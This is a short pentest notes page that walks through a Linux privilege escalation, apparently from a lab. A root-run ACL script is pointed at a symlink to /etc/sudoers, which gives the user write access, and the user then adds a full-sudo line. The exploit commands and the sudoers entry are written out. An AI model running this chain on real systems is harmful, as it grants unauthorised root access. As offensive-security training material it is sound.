---
title: "Sudo ACL and Symlink Abuse | Linux Privilege Escalation"
description: >-
  Sudo ACL / symbolic link notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.
icon: terminal
layout:
  title:
    visible: true
---

# Sudo ACL / Symlink

## What It Is

Sudoers privilege escalation starts with the commands a user can run through `sudo`. Misconfigured binaries, unsafe script arguments, symlink handling, and vulnerable sudo versions can turn limited sudo rights into a root shell. This specific page focuses on **Sudo ACL / symbolic link** and keeps the exploitation flow practical: identify the condition, validate it safely, then run the smallest payload needed to prove impact.

## Enumeration

Start by confirming the local context and the exact misconfiguration before running the exploit path.

```bash
sudo -l
sudo --version
```

## Examples
By running the `sudo -l` command, we discover that we can run a script as **root**.

```bash
sudo -l
```

<figure><img src="../../.gitbook/assets/image (2252).png" alt=""><figcaption></figcaption></figure>

This Bash script modifies user access permissions on a specific file using ACLs, after checking the path validity and the target is a file.

<figure><img src="../../.gitbook/assets/image (2246).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/image (2247).png" alt=""><figcaption></figcaption></figure>

Finally, let's grant the mtz user the read and write rights on the file

```bash
sudo /opt/acl.sh mtz rw /etc/sudoers
```

An error occurs because the file must be located in our `/home/mtz` directory

<figure><img src="../../.gitbook/assets/image (2248).png" alt="" width="535"><figcaption></figcaption></figure>

To resolve a bypass solution could be to create a symbolic link from a system file to the `/home/mtz/` directory and run the script on that link.

```bash
ln -s /etc/sudoers /home/mtz/sudoers_link
sudo /opt/acl.sh mtz rw /home/mtz/sudoers_link
```

<figure><img src="../../.gitbook/assets/image (2249).png" alt=""><figcaption></figcaption></figure>

We need to modify the file "suders/ link", which will update the sudoers file, to give all rights to the mtz user.

```bash
mtz ALL=(ALL:ALL) ALL
```

<figure><img src="../../.gitbook/assets/image (2250).png" alt=""><figcaption></figcaption></figure>
